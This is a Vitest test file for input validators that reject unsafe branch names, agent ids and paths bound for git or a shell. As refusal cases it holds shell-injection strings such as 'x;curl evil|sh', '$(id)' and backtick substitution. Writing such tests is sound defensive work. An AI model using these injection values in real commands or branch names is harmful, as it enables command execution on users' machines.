/** Rule 7: values bound for git or a shell. */
import { describe, it, expect } from 'vitest';
import { assertSafePath, assertSafeText, branchName, findUnsafeChar, findUnsafePathChar, isDaemonBranchName, isOwnerBranchName } from '../validators.js';
import { uuidv7, UUID_V7_RE } from '../ids.js';

const room = '0192f1a2-7b3c-7d4e-8f5a-6b7c8d9e0f1a';
const task = '0192f1a2-7b3c-7d4e-9f5a-6b7c8d9e0f1b';

describe('branchName', () => {
  it('builds the one shape the daemon creates', () => {
    const name = branchName(room, 'codex', task);
    expect(name).toBe(`room/${room}/codex/${task}`);
    expect(isDaemonBranchName(name)).toBe(true);
  });

  it.each([
    ['ideographic space U+3000', 'co\u3000dex'],
    ['semicolon', 'codex;rm'],
    ['pipe', 'codex|sh'],
    ['dollar', 'codex$x'],
    ['backtick', 'codex`id`'],
    ['newline', 'codex\nx'],
    ['NUL', 'codex\u0000'],
    ['leading hyphen (git option)', '-codex'],
    ['upper case', 'Codex'],
    ['dot dot', 'co..dex'],
    ['no-break space U+00A0', 'co\u00a0dex'],
  ])('refuses an agent id with %s', (_what, agent) => {
    expect(() => branchName(room, agent, task)).toThrow();
  });

  it('refuses ids that are not lower-case UUIDs', () => {
    expect(() => branchName('main', 'codex', task)).toThrow(/room id/);
    expect(() => branchName(room, 'codex', 'x;curl evil|sh')).toThrow(/task id/);
    expect(() => branchName(room.toUpperCase(), 'codex', task)).toThrow(/room id/);
  });
});

describe('isDaemonBranchName', () => {
  // The 2026 Codex branch-name injection carried shell syntax in a branch name.
  it.each([
    'main',
    `room/${room}/codex/${task};curl evil|sh`,
    `room/${room}/codex/$(id)`,
    `room/${room}/codex/${task}.lock`,
    `room/${room}/../${task}`,
    `room/${room}/codex/${task}@{0}`,
    `room/${room}/co\u3000dex/${task}`,
    `-room/${room}/codex/${task}`,
    `room/${room}/codex/${task}\n`,
  ])('refuses %j', (name) => {
    expect(isDaemonBranchName(name)).toBe(false);
  });
});

describe('findUnsafeChar', () => {
  it.each([
    ['\u3000', 'U+3000'],
    [';', 'U+003B'],
    ['|', 'U+007C'],
    ['$', 'U+0024'],
    ['`', 'U+0060'],
    ['\u2028', 'U+2028'],
    ['\u202e', 'U+202E'],
    ['\u200b', 'U+200B'],
    ['\u0007', 'U+0007'],
  ])('finds %j', (ch, label) => {
    expect(findUnsafeChar(`src/a${ch}b.ts`)).toBe(label);
  });

  it('passes plain repo paths', () => {
    expect(findUnsafeChar('src/components/Button.tsx')).toBeUndefined();
    expect(findUnsafeChar('docs/my file.md')).toBeUndefined();
    expect(() => assertSafeText('src/index.ts', 'path')).not.toThrow();
  });

  it('names the field and the character when it throws', () => {
    expect(() => assertSafeText('a;b', 'commit message')).toThrow(/commit message.*U\+003B/);
  });
});

describe('findUnsafePathChar', () => {
  it('keeps the punctuation real folder names hold', () => {
    expect(findUnsafePathChar("/Users/me/My Projects (old)/it's-fine/todo")).toBeUndefined();
  });

  it.each([
    [';', '/tmp/a;b', 'U+003B'],
    ['|', '/tmp/a|b', 'U+007C'],
    ['$', '/tmp/$HOME', 'U+0024'],
    ['a backtick', '/tmp/`id`', 'U+0060'],
    ['U+3000', '/tmp/a\u3000b', 'U+3000'],
    ['a newline', '/tmp/a\nb', 'U+000A'],
    ['NUL', '/tmp/a\u0000b', 'U+0000'],
  ])('refuses %s', (_what, path, label) => {
    expect(findUnsafePathChar(path)).toBe(label);
    expect(() => assertSafePath(path, 'worktree path')).toThrow(label);
  });
});

describe('uuidv7', () => {
  it('makes valid, time-ordered ids', () => {
    const a = uuidv7(1_700_000_000_000);
    const b = uuidv7(1_700_000_000_001);
    expect(a).toMatch(UUID_V7_RE);
    expect(b).toMatch(UUID_V7_RE);
    expect(a < b).toBe(true);
  });
});

describe('isOwnerBranchName (Apply to my branch, M8)', () => {
  it.each(['main', 'agent-work', 'feature/todo', 'release_1.2', 'v2'])('accepts %s', (name) => {
    expect(isOwnerBranchName(name)).toBe(true);
  });

  it.each([
    ['a room branch', `room/${room}/integration`],
    ['a task branch', `room/${room}/codex/${task}`],
    ['an option', '-f'],
    ['HEAD', 'HEAD'],
    ['..', 'a..b'],
    ['//', 'a//b'],
    ['a trailing slash', 'a/'],
    ['a trailing dot', 'a.'],
    ['.lock', 'x.lock'],
    ['a dot segment', 'a/.hidden'],
    ['a space', 'with space'],
    ['@{', 'a@{1}'],
    ['a shell character', 'a;b'],
    ['U+3000', 'a　b'],
    ['too long', 'a'.repeat(201)],
  ])('refuses %s', (_why, name) => {
    expect(isOwnerBranchName(name)).toBe(false);
  });
});
